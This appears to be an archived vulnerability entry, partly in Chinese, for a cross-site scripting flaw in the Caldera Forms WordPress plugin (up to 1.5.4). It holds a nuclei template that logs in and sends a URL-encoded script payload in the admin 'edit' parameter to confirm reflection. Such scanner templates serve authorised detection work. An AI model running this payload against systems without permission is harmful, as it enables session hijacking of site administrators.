---
title: 'wp-caldera-forms-xss: Caldera Forms <= 1.5.4 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: calderaf
product: Caldera Forms
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-caldera-forms-xss.yaml
biupoc_url: https://poc.biu.life/ti/n_sgDkA-ykiGXomEHPaKAaCXIcpHH9BzObitrOuE1T6hHUZWw4fumjJLTQjbZtJrZP2Tsg9Xi1pGm6Ia7DkEzv9NlSBKIoKL1OOhdEkjAmC6Krol
references:
- https://wpscan.com/vulnerability/c70219da-eab2-4d0b-ac5a-77f6d565ef31/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/caldera-forms/caldera-forms-154-cross-site-scripting
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-caldera-forms-more-than-contact-forms-cross-site-scripting-1-5-4/
- https://patchstack.com/database/wordpress/plugin/caldera-forms/vulnerability/wordpress-caldera-forms-plugin-1-5-4-authenticated-cross-site-scripting-xss-vulnerability
- https://www.exploit-db.com/exploits/44489
- https://github.com/advisories/GHSA-jcxc-mh25-387r
- https://nvd.nist.gov/vuln/detail/CVE-2018-7747
- https://seguridadwp.es/vulnerabilidades-wp/2017/09/caldera-forms-caldera-forms-1-5-4-cross-site-scripting-4e317396
- https://wpscan.com/vulnerability/472c8d78-6382-4557-9669-9cda0709d83c/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/caldera-forms/caldera-forms-1591-cross-site-scripting
---

# wp-caldera-forms-xss: Caldera Forms <= 1.5.4 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/n_sgDkA-ykiGXomEHPaKAaCXIcpHH9BzObitrOuE1T6hHUZWw4fumjJLTQjbZtJrZP2Tsg9Xi1pGm6Ia7DkEzv9NlSBKIoKL1OOhdEkjAmC6Krol) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Caldera Forms
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The Caldera Forms WordPress plugin before 1.5.4 is affected by an cross-site scripting (XSS) vulnerability. Due to insufficient input sanitization and output escaping, attackers can inject arbitrary JavaScript via form submissions, which is then executed for users viewing entries or confirmations.

## PoC

```yaml
id: wp-caldera-forms-xss

info:
  name: Caldera Forms <= 1.5.4 - Cross-Site Scripting
  author: theamanrawat
  severity: medium
  description: |
    The Caldera Forms WordPress plugin before 1.5.4 is affected by an cross-site scripting (XSS) vulnerability. Due to insufficient input sanitization and output escaping, attackers can inject arbitrary JavaScript via form submissions, which is then executed for users viewing entries or confirmations.
  impact: |
    Attackers can inject malicious scripts into forms, potentially leading to session hijacking or theft of sensitive information when users (including admins) view injected entries.
  remediation: |
    Update the Caldera Forms plugin to version 1.5.5 or later.
  reference:
    - https://wpscan.com/vulnerability/c70219da-eab2-4d0b-ac5a-77f6d565ef31
    - https://wordpress.org/plugins/caldera-forms
  classification:
    cwe-id: CWE-79
    cpe: cpe:2.3:a:calderaf:caldera_forms:*:*:*:*:*:wordpress:*:*
  metadata:
    verified: true
    max-requests: 1
    public-www: "/wp-content/plugins/caldera-forms/"
  tags: wordpress,wp,wp-plugin,caldera-forms,xss,vuln,wpscan

flow: http(1) && http(2)

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        log={{username}}&pwd={{password}}&wp-submit=Log+In

    matchers:
      - type: dsl
        dsl:
          - status_code == 302
          - contains(header, "wordpress_logged_in")
        condition: and
        internal: true

  - raw:
      - |
        GET /wp-admin/admin.php?page=caldera-forms&edit=%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains_all(body, "caldera-forms", "form_id_field", "<script>alert(document.domain)</script>")'
        condition: and
# digest: 4a0a004730450221009ad54326f17b414a4973a9f9500453647d593696c24e282fc2543b3809fa2c8002205559d5f46534e23fea6326889d5c6d7cdfe3411679d3662e7b517ca65098bb9d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-caldera-forms-xss-caldera-forms-1-5-4-cross-site-scripting.yaml`](../../pocs/2026/2026_wp-caldera-forms-xss-caldera-forms-1-5-4-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-caldera-forms-xss.yaml
- https://wpscan.com/vulnerability/c70219da-eab2-4d0b-ac5a-77f6d565ef31/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/caldera-forms/caldera-forms-154-cross-site-scripting
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-caldera-forms-more-than-contact-forms-cross-site-scripting-1-5-4/
- https://patchstack.com/database/wordpress/plugin/caldera-forms/vulnerability/wordpress-caldera-forms-plugin-1-5-4-authenticated-cross-site-scripting-xss-vulnerability
- https://www.exploit-db.com/exploits/44489
- https://github.com/advisories/GHSA-jcxc-mh25-387r
- https://nvd.nist.gov/vuln/detail/CVE-2018-7747
- https://seguridadwp.es/vulnerabilidades-wp/2017/09/caldera-forms-caldera-forms-1-5-4-cross-site-scripting-4e317396
- https://wpscan.com/vulnerability/472c8d78-6382-4557-9669-9cda0709d83c/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/caldera-forms/caldera-forms-1591-cross-site-scripting
